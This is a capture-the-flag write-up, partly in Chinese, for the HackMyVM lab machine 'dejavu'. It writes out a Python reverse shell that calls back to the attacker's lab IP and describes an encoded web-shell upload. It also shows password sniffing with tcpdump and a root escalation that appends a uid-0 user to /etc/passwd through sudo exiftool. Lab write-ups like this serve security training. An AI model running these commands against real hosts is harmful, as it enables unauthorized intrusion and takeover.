---
date: 2025-05-24T11:30:49+08:00
title : 'HackMyVM-dejavu'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -p- 192.168.31.53 --min-rate 5000
Starting Nmap 7.95 ( https://nmap.org ) at 2025-05-23 23:31 EDT
Nmap scan report for dejavu (192.168.31.53)
Host is up (0.00028s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 08:00:27:4B:13:FF (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 3.22 seconds

$ feroxbuster -u 'http://192.168.31.53/' -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt --random-agent -x php,html,txt,zip -C 404,502,403

200      GET      774l     4059w    70143c http://192.168.31.53/info.php
200      GET       15l       74w     6147c http://192.168.31.53/icons/ubuntu-logo.png
200      GET      375l      964w    10918c http://192.168.31.53/
200      GET      375l      964w    10918c http://192.168.31.53/index.html
```

打开 info 就是普通的 info

![截图 1](assets/001.png)

![截图 2](assets/002.png)

```text
<!-- /S3cR3t -->
```

![截图 3](assets/003.png)

允许传 .phtml

我用 AntSword_base64.phtml 的加密马 去绕过 disable_functions

可以看到正常解析

直接就绕过来了

先传一个 2.py 文件

内容是

```text
import socket,os,pty
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("192.168.31.187",1234))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
pty.spawn("/bin/bash")
```

然后再用这个执行

```text
(remote) www-data@dejavu:/var/www/html/.HowToEliminateTheTenMostCriticalInternetSecurityThreats/S3cR3t$ sudo -l
Matching Defaults entries for www-data on dejavu:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User www-data may run the following commands on dejavu:
    (robert) NOPASSWD: /usr/sbin/tcpdump
(remote) www-data@dejavu:/var/www/html/.HowToEliminateTheTenMostCriticalInternetSecurityThreats/S3cR3t$ id robert
uid=1000(robert) gid=1000(robert) groups=1000(robert),1001(pcap)

(remote) www-data@dejavu:/var/www/html/.HowToEliminateTheTenMostCriticalInternetSecurityThreats/S3cR3t$ ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host
       valid_lft forever preferred_lft forever
2: enp0s3: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc fq_codel state UP group default qlen 1000
    link/ether 08:00:27:4b:13:ff brd ff:ff:ff:ff:ff:ff
    inet 192.168.31.53/24 brd 192.168.31.255 scope global dynamic enp0s3
       valid_lft 39495sec preferred_lft 39495sec
    inet6 fe80::a00:27ff:fe4b:13ff/64 scope link
       valid_lft forever preferred_lft forever
(remote) www-data@dejavu:/var/www/html/.HowToEliminateTheTenMostCriticalInternetSecurityThreats/S3cR3t$ sudo -u robert /usr/sbin/tcpdump -i lo
tcpdump: verbose output suppressed, use -v or -vv for full protocol decode
listening on lo, link-type EN10MB (Ethernet), capture size 262144 bytes
04:31:01.750238 IP localhost.34104 > localhost.ftp: Flags [S], seq 3437452377, win 65495, options [mss 65495,sackOK,TS val 138228786 ecr 0,nop,wscale 7], length 0
04:31:01.750245 IP localhost.ftp > localhost.34104: Flags [S.], seq 2194012849, ack 3437452378, win 65483, options [mss 65495,sackOK,TS val 138228786 ecr 138228786,nop,wscale 7], length 0
04:31:01.750251 IP localhost.34104 > localhost.ftp: Flags [.], ack 1, win 512, options [nop,nop,TS val 138228786 ecr 138228786], length 0
04:31:01.750841 IP localhost.ftp > localhost.34104: Flags [P.], seq 1:21, ack 1, win 512, options [nop,nop,TS val 138228787 ecr 138228786], length 20: FTP: 220 (vsFTPd 3.0.3)
04:31:01.750968 IP localhost.34104 > localhost.ftp: Flags [.], ack 21, win 512, options [nop,nop,TS val 138228787 ecr 138228787], length 0
04:31:01.750992 IP localhost.34104 > localhost.ftp: Flags [P.], seq 1:14, ack 21, win 512, options [nop,nop,TS val 138228787 ecr 138228787], length 13: FTP: USER robert
04:31:01.750993 IP localhost.ftp > localhost.34104: Flags [.], ack 14, win 512, options [nop,nop,TS val 138228787 ecr 138228787], length 0
04:31:01.751003 IP localhost.ftp > localhost.34104: Flags [P.], seq 21:55, ack 14, win 512, options [nop,nop,TS val 138228787 ecr 138228787], length 34: FTP: 331 Please specify the password.
04:31:01.751007 IP localhost.34104 > localhost.ftp: Flags [.], ack 55, win 512, options [nop,nop,TS val 138228787 ecr 138228787], length 0
04:31:01.751010 IP localhost.34104 > localhost.ftp: Flags [P.], seq 14:32, ack 55, win 512, options [nop,nop,TS val 138228787 ecr 138228787], length 18: FTP: PASS 9737bo0hFx4
04:31:01.751011 IP localhost.ftp > localhost.34104: Flags [.], ack 32, win 512, options [nop,nop,TS val 138228787 ecr 138228787], length 0
04:31:01.758828 IP localhost.ftp > localhost.34104: Flags [P.], seq 55:78, ack 32, win 512, options [nop,nop,TS val 138228795 ecr 138228787], length 23: FTP: 230 Login successful.
04:31:01.758832 IP localhost.34104 > localhost.ftp: Flags [.], ack 78, win 512, options [nop,nop,TS val 138228795 ecr 138228795], length 0
04:31:01.758844 IP localhost.34104 > localhost.ftp: Flags [P.], seq 32:38, ack 78, win 512, options [nop,nop,TS val 138228795 ecr 138228795], length 6: FTP: QUIT
04:31:01.758847 IP localhost.ftp > localhost.34104: Flags [.], ack 38, win 512, options [nop,nop,TS val 138228795 ecr 138228795], length 0
04:31:01.758861 IP localhost.ftp > localhost.34104: Flags [P.], seq 78:92, ack 38, win 512, options [nop,nop,TS val 138228795 ecr 138228795], length 14: FTP: 221 Goodbye.
04:31:01.758862 IP localhost.34104 > localhost.ftp: Flags [.], ack 92, win 512, options [nop,nop,TS val 138228795 ecr 138228795], length 0
04:31:01.758940 IP localhost.34104 > localhost.ftp: Flags [F.], seq 38, ack 92, win 512, options [nop,nop,TS val 138228795 ecr 138228795], length 0
04:31:01.759464 IP localhost.ftp > localhost.34104: Flags [F.], seq 92, ack 39, win 512, options [nop,nop,TS val 138228796 ecr 138228795], length 0
04:31:01.759467 IP localhost.34104 > localhost.ftp: Flags [.], ack 93, win 512, options [nop,nop,TS val 138228796 ecr 138228796], length 0

$ ssh robert@192.168.31.53
robert@192.168.31.53's password: 9737bo0hFx4
robert@dejavu:~$ id
uid=1000(robert) gid=1000(robert) groups=1000(robert),1001(pcap)

robert@dejavu:~$ cat user.txt
HMV{c8b75037150fbdc49f6c941b72db0d7c}
```

这里改啥都会涉及文件属主的问题，所以我们有两个方向

```text
robert@dejavu:~$ sudo -l
sudo: /etc/sudoers.d/robert is owned by uid 1000, should be 0
Matching Defaults entries for robert on dejavu:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User robert may run the following commands on dejavu:
    (root) NOPASSWD: /usr/local/bin/exiftool

robert@dejavu:~$ sudo exiftool -FilePermissions='-rw-rw-rw-' /etc/passwd
sudo: /etc/sudoers.d/robert is owned by uid 1000, should be 0
    1 image files updated

robert@dejavu:~$ ls -la /etc/passwd
-rw-rw-rw- 1 root root 1882 May 13  2022 /etc/passwd

robert@dejavu:~$ echo 'hacker:$1$DhMw2ANK$s0Iu1RQPCyn8jbR7asAjl0:0:0:hack,,,:/root:/bin/bash' >> /etc/passwd
robert@dejavu:~$ su hacker
Password:111111

root@dejavu:~# cat r0ot.tXt
HMV{c62d75d636f66450980dca2c4a3457d8}
```

或者用 https://github.com/convisolabs/CVE-2021-22204-exiftool
